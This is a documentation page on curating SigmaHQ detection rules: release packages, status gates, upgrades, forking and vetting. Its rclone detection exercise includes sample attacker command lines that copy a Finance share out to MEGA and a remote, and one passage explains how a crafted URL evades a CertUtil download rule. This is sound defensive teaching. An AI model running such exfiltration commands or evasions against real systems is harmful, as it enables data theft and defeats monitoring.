---
icon: book
title: Managing rule packs
description: Start from a pinned SigmaHQ package, promote rules by status, fork without losing upgrades, and vet every rule from anywhere else.
---

A single management tool can turn a SigmaHQ rule that was quiet elsewhere into hundreds of alerts a day on your network. With more than 3,000 rules in the [SigmaHQ repository](https://github.com/SigmaHQ/sigma), it helps to start with a release package you can track in Git.

Keeping local exceptions separate lets you update the package without having to repeat your tuning each time. The same tests you use to decide which SigmaHQ rules can page the team will help you assess a rule from another publisher.

> [!TIP] Page summary
> - Pin `sigma_core.zip` from the [latest release](https://github.com/SigmaHQ/sigma/releases/latest) in `rules/upstream/`, minus log sources you don't collect, and leave its files unedited.
> - Gate every pull request on `sigma check --fail-on-issues` and the tests in [Testing and deployment](/docs/detection-as-code/deployment).
> - Build a shadow set below `test` and a production set from `test` up with the [status gate](#build-your-own-gate).
> - Tune with [filter files](/docs/filtering) that name rules by `id`. Fork with a new `id` and `related: type: derived`.
> - Before each upgrade, look up every newly deprecated `id` in `filters/` and `rules/local/`.
> - Search SigmaHQ before adopting a rule from anywhere else.

The folder layout these steps assume is in [Detection as code](/docs/detection-as-code#repository-layout).

## SigmaHQ folders and fields

A SigmaHQ rule's folder tells you how it's meant to be used.

| Folder | What it holds | Alert on it? |
| --- | --- | --- |
| `rules/` | Generic rules for a technique, whoever uses it | Yes, by status and level |
| `rules-emerging-threats/` | Specific exploits, malware and actors, filed by year | Yes, with review |
| `rules-threat-hunting/` | Broad hunting leads, mostly `low` and `medium` | No, run them as scheduled hunts |
| `rules-placeholder/` | Templates such as `%Administrators%`, filled in at conversion | Only after you supply the values |
| `deprecated/`, `unsupported/` | Replaced rules, and rules that can't run as written | No |

New SigmaHQ rules start as `experimental`, and a [script](https://github.com/SigmaHQ/sigma/blob/master/tests/promote_rules_status.py) promotes them to `test` after 300 days without a change. The [specification](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-rules-specification.md#status) defines `status` as `experimental` (could be noisy), `test` (mostly stable) or `stable` (fit for production), plus `deprecated` and `unsupported`.

## Release packages

Each SigmaHQ release sorts its rules into five ZIP files by status and level, with Core the strictest. Releases come every one to three months, tagged `rYYYY-MM-DD`.

| Package | Status | Level | Folders |
| --- | --- | --- | --- |
| Core | `test` and up | `high` and up | `rules/` |
| Core+ | `test` and up | `medium` and up | `rules/` |
| Core++ | `experimental` and up | `medium` and up | `rules/` |
| Emerging threats add-on | `experimental` and up | `medium` and up | `rules-emerging-threats/` |
| All rules | `experimental` and up | `medium` and up | both |

No package holds `low` or `informational` rules or the hunting and placeholder folders, and the [package notes](https://github.com/SigmaHQ/sigma/blob/master/Releases.md) advise against alerting on anything outside them. The files are `sigma_core.zip`, `sigma_core+.zip`, `sigma_core++.zip`, `sigma_emerging_threats_addon.zip` and `sigma_all_rules.zip`.

## Choose a starting pack

Start with Core alone so you have room to investigate a few rules at a time. If you start with Core+ and get 400 alerts on the first day, it can be hard to tell a mapping mistake from a rule that needs tuning.

A quiet deployment needs checking too. Confirm that your [log sources](/docs/coverage/telemetry) are arriving and that the mapped queries match known events. A `registry_set` rule can convert successfully against an index that contains no registry events. Leave out the folders for sources you don't collect so those rules don't inflate your coverage figures.

```bash
unzip sigma_core.zip -x 'rules/windows/registry/*' -d rules/upstream
```

Filter or lower the level of any rule in SigmaHQ's [known-FPs.csv](https://github.com/SigmaHQ/sigma/blob/master/.github/workflows/known-FPs.csv) first. Those rules fire on a stock install. The file lists about 85 accepted matches from the [Goodlog Tests](https://github.com/SigmaHQ/sigma/blob/master/.github/workflows/goodlog-tests.yml), which run every Windows rule against Nextron's baseline event logs.

Once you've checked that Core is working and the alert volume is manageable, add the emerging threats package. Introduce Core+ one rule at a time and keep Core++ in [shadow mode](#promoting-by-status). Allow a few weeks of tuning at each step.

## Build your own gate

You can rebuild any package from a release tag with your own status and level limits. The packaging script's documented example uses `--min-status testing` and `--types`, which the script rejects, so copy these flags.

```bash
git clone --branch r2026-07-01 --depth 1 https://github.com/SigmaHQ/sigma.git
cd sigma
python3 tests/sigma-package-release.py \
  --min-status test --min-level high \
  --rule-types generic --outfile sigma-custom.zip
```

A [pipeline](/docs/data-quality/field-mapping) enforces the same gate at conversion time for rules from any source, your own included. Packages only gate SigmaHQ's rules. A second pipeline with the opposite condition builds the shadow set from the same folder.

```yaml [pipelines/production-gate.yml]
name: Production gate
priority: 10
transformations:
  - id: block_experimental
    type: rule_failure
    message: Rule status is below test
    rule_conditions:
      - type: rule_attribute
        attribute: status
        op: lt
        value: test
  - id: block_low_levels
    type: rule_failure
    message: Rule level is below high
    rule_conditions:
      - type: rule_attribute
        attribute: level
        op: lt
        value: high
```

```yaml [pipelines/shadow-only.yml]
name: Shadow only
priority: 10
transformations:
  - id: only_experimental
    type: rule_failure
    message: Rule is already in production
    rule_conditions:
      - type: rule_attribute
        attribute: status
        op: gte
        value: test
```

```bash
sigma convert -t splunk -p splunk_windows --filter filters/ rules/ -o /dev/null
sigma convert -t splunk -p splunk_windows -p pipelines/production-gate.yml --filter filters/ -s rules/ -o build/production.conf
sigma convert -t splunk -p splunk_windows -p pipelines/shadow-only.yml --filter filters/ -s rules/ -o build/shadow.conf
```

The gated runs need `-s` (`--skip-unsupported`). It skips refused rules, but it also hides rules that fail for other reasons, so the first command converts every rule without it and fails the build on a real error, as [Schemas and field mapping](/docs/data-quality/field-mapping#a-folder-of-rules) warns. Deploy `shadow.conf` as searches into a summary index and `production.conf` as alerts.

## Promoting by status

Moving a rule out of shadow mode changes who has to respond to its matches. As you follow the status changes below, consider what you'd want to know about the volume and quality of those matches before asking someone to take a page.

<Flow title="A rule's status from first commit to retirement" :steps="[
  { label: 'experimental', kind: 'state', sub: 'shadow mode, nobody paged' },
  { label: 'test', kind: 'state', sub: 'production at its stated level', via: 'two weeks reviewed' },
  { label: 'stable', kind: 'state', sub: 'no logic changes, no open tuning', via: 'three months' },
  { label: 'deprecated', kind: 'state', sub: 'replacement named in related', via: 'replaced' },
]" />

Agree on a budget first. For example, once you've finished tuning a `high` rule you might aim for fewer than one alert a day on average across the whole estate, while allowing a few minutes each day to review matches from a `medium` rule.

If a rule exceeds that budget, keep it in shadow mode while you work on the filters or move it to a scheduled hunt. Lowering the `level` can also make sense for an upstream `medium` rule whose main value is the context it gives an investigator.

Promotion is a one-line pull request that records the shadow-mode matches, the true positives and what was tuned. Update `modified` whenever a rule's title, detection, level, log source or status changes, because deprecation checks and SigmaHQ's promotion script rely on it.

## Pin and upgrade

| Method | Good for |
| --- | --- |
| Release ZIP unzipped into `rules/upstream/` | Small teams who want SigmaHQ's curated set |
| Git submodule in `vendor/sigma` | `git diff` between releases and a pinned commit |
| Sparse checkout of the folders you deploy | Large repositories that need only `rules/windows` or `rules-emerging-threats` |

Pin a release tag so the team has a chance to review each upgrade before it affects production. Following `master` would let the contents change between builds.

```bash
git submodule add https://github.com/SigmaHQ/sigma.git vendor/sigma
git -C vendor/sigma fetch --tags
git -C vendor/sigma checkout r2026-07-01
git add vendor/sigma
git commit -m "Pin SigmaHQ rules to r2026-07-01"
```

```bash
cd vendor/sigma
git diff --stat r2026-04-01 r2026-07-01 -- rules/ rules-emerging-threats/
git diff --name-status r2026-04-01 r2026-07-01 -- deprecated/
```

Before deploying a new release, run it against your stored [test events](/docs/first-detection#prove-it-with-events). Check rules with a new `modified` date for events they didn't match before.

A change in status can affect your deployment too. Promotion to `test` can bring a rule into Core and through your status gate without anyone on your team reviewing it.

To find what replaced a deprecated rule, search for its `id`, since the replacement usually lists it with `type: obsolete`. Deprecated rules move to `deprecated/` with the same `id`, and their own `related` entries are inconsistent.

```yaml [rules/upstream/windows/process_creation/proc_creation_win_nltest_recon.yml]
title: Potential Recon Activity Via Nltest.EXE
id: 5cc90652-4cbd-4241-aa3b-4b462fa5a248
related:
  - id: 410ad193-a728-4107-bc79-4419789fcbf8
    type: similar
  - id: 903076ff-f442-475a-b667-4f246bcc203b
    type: similar
  - id: 77815820-246c-47b8-9741-e0def3f57308
    type: obsolete
```

```bash
git -C vendor/sigma diff --name-only --diff-filter=AR r2026-04-01 r2026-07-01 -- deprecated/ |
while read -r f; do
  id=$(awk '/^id:/ {print $2; exit}' "vendor/sigma/$f")
  echo "== $f $id"
  grep -rl "$id" vendor/sigma/rules vendor/sigma/rules-emerging-threats filters/ rules/local/
done
```

| Hit in | Meaning |
| --- | --- |
| `vendor/sigma` | Usually the replacement |
| `filters/` | An exclusion that now does nothing, with no error |
| `rules/local/` | A fork that may duplicate the replacement |

Deprecate your own rules the same way, and keep the file for a release or two so a search for the old `id` finds an explanation.

## Forking an upstream rule

Tune an upstream rule with a [filter file](/docs/filtering) that names it by `id`, so the next release replaces the rule without a merge. Fork when a filter isn't enough, for a variant upstream misses, a different level, or a field only your endpoint detection and response (EDR) agent records. The [specification](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-rules-specification.md#identification) asks for a new `id` when the logic changes substantially or when both rules may stay active, and the fork points back with `related`.

| `related` type | Meaning |
| --- | --- |
| `derived` | Derived from the referenced rule, which may stay active |
| `obsolete` | Replaces the referenced rule, which is now retired |
| `merged` | Merged from the referenced rules |
| `renamed` | Previously had the referenced `id` |
| `similar` | Related, such as the same logic on another log source |

Keeping the upstream `id` is the common mistake. Filters then apply to both, and the next upgrade collides with the fork. `sigma check --fail-on-issues rules/` reports it as an `IdentifierCollisionIssue`, but only when one run covers `upstream/` and `local/`.

SigmaHQ's rclone rule catches a renamed copy only through `Description`, which this team's EDR doesn't record, so the fork adds rclone's command-line structure on any binary. Ransomware operators often rename rclone, and NCC Group once found it as `svchost.exe`.

```sigma live exercise focus="3-5,32-41"
title: Rclone execution, including renamed binaries
id: 4c1e8a52-7d3b-4f60-9a2e-5b8c0d1f6e73
related:
  - id: e37db05d-d1f9-49c8-b464-cee1a4b11638 # PUA - Rclone Execution (SigmaHQ)
    type: derived
status: experimental
description: Detects rclone, including renamed copies, by its command-line structure
author: Contoso detection team
date: 2026-12-18
tags:
  - attack.exfiltration
  - attack.t1567.002
logsource:
  product: windows
  category: process_creation
detection:
  selection_specific_options:
    CommandLine|contains|all:
      - '--config '
      - '--no-check-certificate '
      - ' copy '
  selection_rclone_img:
    - Image|endswith: '\rclone.exe'
    - Description: 'Rsync for cloud storage'
  selection_rclone_cli:
    CommandLine|contains:
      - 'copy'
      - 'sync'
      - 'config'
      - 'remote'
      - 'mega'
  selection_renamed_verb:
    CommandLine|contains:
      - ' copy '
      - ' sync '
  selection_renamed_flags:
    CommandLine|contains:
      - '--transfers'
      - '--multi-thread-streams'
      - '--ignore-existing'
  condition: selection_specific_options or all of selection_rclone_*
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker runs rclone to copy the Finance share to MEGA", "Image": "C:\\Users\\Public\\rclone.exe", "CommandLine": "rclone.exe copy C:\\Shares\\Finance mega:finance --transfers 8"},
  {"_expect": true, "_note": "An attacker runs rclone renamed as svcupd.exe to copy Finance files out", "Image": "C:\\ProgramData\\svcupd.exe", "CommandLine": "svcupd.exe copy \\\\FS01\\Finance remote:loot --config C:\\ProgramData\\rc.conf --transfers 16 --ignore-existing"},
  {"_expect": false, "_note": "A user mirrors a data folder to a backup drive with robocopy", "Image": "C:\\Windows\\System32\\Robocopy.exe", "CommandLine": "robocopy C:\\Data D:\\Backup /MIR /MT:16"},
  {"_expect": false, "_note": "A developer sets a global line-ending option in git", "Image": "C:\\Program Files\\Git\\cmd\\git.exe", "CommandLine": "git.exe config --global core.autocrlf true"}
]
```

The renamed rclone event is still **Missed**, even though the new selections describe it. Before reading on, find out why, and fix the rule so the [renamed binary](/docs/deeper/renamed) is caught while `robocopy` and `git` stay quiet.

## The fixed fork

> [!SUCCESS]- Show the answer
> The condition doesn't reference the new selections, and unused selections don't appear in the converted query. `sigma check` reports this as a `DanglingDetectionIssue`. Adding `or all of selection_renamed_*` fixes it, and requiring a copy verb plus a tuning flag keeps a generic `copy` from matching.

```sigma live focus="41"
title: Rclone execution, including renamed binaries
id: 4c1e8a52-7d3b-4f60-9a2e-5b8c0d1f6e73
related:
  - id: e37db05d-d1f9-49c8-b464-cee1a4b11638 # PUA - Rclone Execution (SigmaHQ)
    type: derived
status: experimental
description: Detects rclone, including renamed copies, by its command-line structure
author: Contoso detection team
date: 2026-12-18
tags:
  - attack.exfiltration
  - attack.t1567.002
logsource:
  product: windows
  category: process_creation
detection:
  selection_specific_options:
    CommandLine|contains|all:
      - '--config '
      - '--no-check-certificate '
      - ' copy '
  selection_rclone_img:
    - Image|endswith: '\rclone.exe'
    - Description: 'Rsync for cloud storage'
  selection_rclone_cli:
    CommandLine|contains:
      - 'copy'
      - 'sync'
      - 'config'
      - 'remote'
      - 'mega'
  selection_renamed_verb:
    CommandLine|contains:
      - ' copy '
      - ' sync '
  selection_renamed_flags:
    CommandLine|contains:
      - '--transfers'
      - '--multi-thread-streams'
      - '--ignore-existing'
  condition: selection_specific_options or all of selection_rclone_* or all of selection_renamed_*
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker runs rclone to copy the Finance share to MEGA", "Image": "C:\\Users\\Public\\rclone.exe", "CommandLine": "rclone.exe copy C:\\Shares\\Finance mega:finance --transfers 8"},
  {"_expect": true, "_note": "An attacker runs rclone renamed as svcupd.exe to copy Finance files out", "Image": "C:\\ProgramData\\svcupd.exe", "CommandLine": "svcupd.exe copy \\\\FS01\\Finance remote:loot --config C:\\ProgramData\\rc.conf --transfers 16 --ignore-existing"},
  {"_expect": false, "_note": "A user mirrors a data folder to a backup drive with robocopy", "Image": "C:\\Windows\\System32\\Robocopy.exe", "CommandLine": "robocopy C:\\Data D:\\Backup /MIR /MT:16"},
  {"_expect": false, "_note": "A developer sets a global line-ending option in git", "Image": "C:\\Program Files\\Git\\cmd\\git.exe", "CommandLine": "git.exe config --global core.autocrlf true"}
]
```

If the fork matches all the events upstream does, disable the upstream rule so one event doesn't raise two alerts. If SigmaHQ accepts the improvement, delete the fork. Keep the upstream `author` and the `related` link, which covers most of what the [licence](#licences) asks.

## Other rule sources

A SigmaHQ rule has passed schema checks, review and tests against baseline Windows logs. A rule from a blog post may not have run against a single event.

| Source | Format and quality notes |
| --- | --- |
| [Hayabusa rules](https://github.com/Yamato-Security/hayabusa-rules) | SigmaHQ copies for an EVTX scanner, with concrete `Channel` and `EventID` and new rule IDs |
| [Chainsaw](https://github.com/WithSecureLabs/chainsaw) | Runs a SigmaHQ checkout over EVTX with a mapping file. Its own `rules/` use a Chainsaw format |
| [The DFIR Report](https://github.com/The-DFIR-Report/Sigma-Rules) | Public rules now go straight to SigmaHQ, so search there for the report's name |
| Researcher repositories such as [mdecrevoisier/SIGMA-detection-rules](https://github.com/mdecrevoisier/SIGMA-detection-rules) | Good ideas, often older syntax and local field names |
| Threat reports and blog posts | Written fast for one sample, rarely tested on benign data |
| [detections.ai](https://detections.ai/) | Shared Sigma, KQL, SPL and YARA library with an AI drafting assistant. Expect wrong-schema fields such as `NewProcessName` in a Sysmon rule |
| [SOC Prime](https://socprime.com/) | Sigma marketplace where most rule code is Premium, so you can't read the logic before you pay |

For your SIEM, convert the SigmaHQ original that a Hayabusa rule's `related` points to, as a filter names rules by `id` and doesn't follow a copy. Hayabusa's copies follow the forking convention but target raw Security events such as 5156 with `Application` and `%%14592`.

Rules from a threat report are emerging threats. Run them over the last 30 to 90 days, expect to retire them within months, and generalise any that describe behaviour into a maintained rule. Keep a Sigma copy of each rule you adopt. The SIEM query is build output that two analysts can't review.

## Vendor repositories

None of the vendors' repositories is Sigma, but each is tested across many customers. Read them for logic, exclusions and investigation notes, and rewrite what you keep as Sigma.

| Repository | Format | Licence | Read it for |
| --- | --- | --- | --- |
| [elastic/detection-rules](https://github.com/elastic/detection-rules) | TOML with KQL, EQL or ES\|QL | Elastic License 2.0 | Investigation guides in each rule's `note` |
| [splunk/security_content](https://github.com/splunk/security_content) | YAML with SPL | Apache 2.0 | Risk scoring, filter macros, tests on recorded attack data |
| [Azure/Azure-Sentinel](https://github.com/Azure/Azure-Sentinel) | YAML with KQL | MIT | Analytic rules, and Defender hunting queries under `Hunting Queries/Microsoft 365 Defender/` |

Check which table a KQL query targets before you borrow it, as Defender queries use `DeviceProcessEvents` while Sentinel rules often query `SecurityEvent` or ASIM. The old [Defender hunting queries repository](https://github.com/microsoft/Microsoft-365-Defender-Hunting-Queries) is deprecated in favour of Azure-Sentinel.

## Licences

SigmaHQ uses the [Detection Rule License 1.1](https://github.com/SigmaHQ/Detection-Rule-License), which allows commercial use with two duties. Shared rules must keep the author, a link and the licence, and alerts from the rules must keep the author. Put the rule's `author` field in your alert output and keep it when you fork.

Record each rule's source and licence before you commit it. MIT and Apache 2.0 ask for the notice to travel with the content. The [Elastic License 2.0](https://github.com/elastic/detection-rules/blob/main/LICENSE.txt) forbids offering the software as a hosted or managed service, which matters to MSSPs.

## Vet a third-party rule

1. Search SigmaHQ first. If a maintained rule exists, adopt it and keep the extra ideas as a [fork](#forking-an-upstream-rule).
2. Run `sigma check --fail-on-issues` and `yamllint`. pySigma rejects the old `| count() by` aggregation, so rewrite it as a [correlation](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-correlation-rules-specification.md). yamllint's `key-duplicates` catches a second `CommandLine|contains:` key that silently drops the first list.
3. Check its log source and fields. A `pipe_created` rule needs Sysmon event 17 or 18. `NewProcessName` under `process_creation` bypasses your pipeline mapping.
4. Read the condition and modifiers. Look for `1 of` where the author meant `all of`, and for path values without `|endswith`.
5. Attack the exclusions. Ask whether an attacker can make their event satisfy each filter.
6. Check the level and false positives. A rule that fires on every `whoami` is not `high`, and `Unknown` means the testing is yours.
7. Keep one event it must match and one benign event from your data it must ignore.
8. Shadow it against 30 days of history before it can page anyone.

An attacker URL with `download.microsoft.com` in its path gets past the Azure-Sentinel rule [CertUtil Used for File Download](https://github.com/Azure/Azure-Sentinel/blob/master/Solutions/Endpoint%20Threat%20Protection%20Essentials/Analytic%20Rules/Certutil-Download-Abuse.yaml), an example for step 5. The rule excludes any command line containing one of four Microsoft hosts.

<Cards>
<Card href="/docs/command-line-matching">Two worked vetting exercises: a rule that matches nothing and one that matches too much.</Card>
</Cards>

## References

- [SigmaHQ rule repository](https://github.com/SigmaHQ/sigma)
- [SigmaHQ release packages (Releases.md)](https://github.com/SigmaHQ/sigma/blob/master/Releases.md)
- [SigmaHQ release workflow](https://github.com/SigmaHQ/sigma/blob/master/.github/workflows/release.yml)
- [Packaging script: tests/sigma-package-release.py](https://github.com/SigmaHQ/sigma/blob/master/tests/sigma-package-release.py)
- [Introducing Sigma rule packages and releases](https://medium.com/sigma-hq/introducing-sigma-rule-packages-releases-76043ce42e81)
- [Sigma rules specification: status and level](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-rules-specification.md)
- [Sigma correlation rules specification](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-correlation-rules-specification.md)
- [pySigma processing conditions](https://github.com/SigmaHQ/pySigma/blob/main/sigma/processing/conditions/rule.py)
- [SigmaHQ rule conventions](https://github.com/SigmaHQ/sigma-specification/blob/main/sigmahq/sigmahq-rule-convention.md)
- [SigmaHQ deprecated rules summary](https://github.com/SigmaHQ/sigma/blob/master/deprecated/deprecated.csv)
- [SigmaHQ promotion script](https://github.com/SigmaHQ/sigma/blob/master/tests/promote_rules_status.py)
- [SigmaHQ: known false positives on baseline logs](https://github.com/SigmaHQ/sigma/blob/master/.github/workflows/known-FPs.csv)
- [NCC Group: Detecting Rclone](https://www.nccgroup.com/research/detecting-rclone-an-effective-tool-for-exfiltration/)
- [SigmaHQ: PUA - Rclone Execution](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_pua_rclone_execution.yml)
- [Hayabusa rules](https://github.com/Yamato-Security/hayabusa-rules)
- [Chainsaw](https://github.com/WithSecureLabs/chainsaw)
- [The DFIR Report: Sigma rules](https://github.com/The-DFIR-Report/Sigma-Rules)
- [mdecrevoisier/SIGMA-detection-rules](https://github.com/mdecrevoisier/SIGMA-detection-rules)
- [detections.ai: About](https://detections.ai/about)
- [detections.ai: Plans](https://detections.ai/pricing)
- [mikecybersec: Detecting ClickFixing with detections.ai](https://mikecybersec.medium.com/detecting-clickfixing-with-detections-ai-community-sourced-detections-ecc774adabf9)
- [SOC Prime: Community subscription](https://help.socprime.com/en/articles/6258420-community)
- [Uncoder IO](https://github.com/UncoderIO/Uncoder_IO)
- [Elastic detection-rules](https://github.com/elastic/detection-rules)
- [Elastic License 2.0 (detection-rules)](https://github.com/elastic/detection-rules/blob/main/LICENSE.txt)
- [Splunk security_content](https://github.com/splunk/security_content)
- [Azure-Sentinel](https://github.com/Azure/Azure-Sentinel)
- [Microsoft-365-Defender-Hunting-Queries (deprecated)](https://github.com/microsoft/Microsoft-365-Defender-Hunting-Queries)
- [Detection Rule License 1.1](https://github.com/SigmaHQ/Detection-Rule-License)
- [SigmaHQ yamllint configuration](https://github.com/SigmaHQ/sigma/blob/master/.yamllint)
- [yamllint: key-duplicates](https://yamllint.readthedocs.io/en/stable/rules.html#module-yamllint.rules.key_duplicates)
- [Azure-Sentinel: CertUtil Used for File Download](https://github.com/Azure/Azure-Sentinel/blob/master/Solutions/Endpoint%20Threat%20Protection%20Essentials/Analytic%20Rules/Certutil-Download-Abuse.yaml)
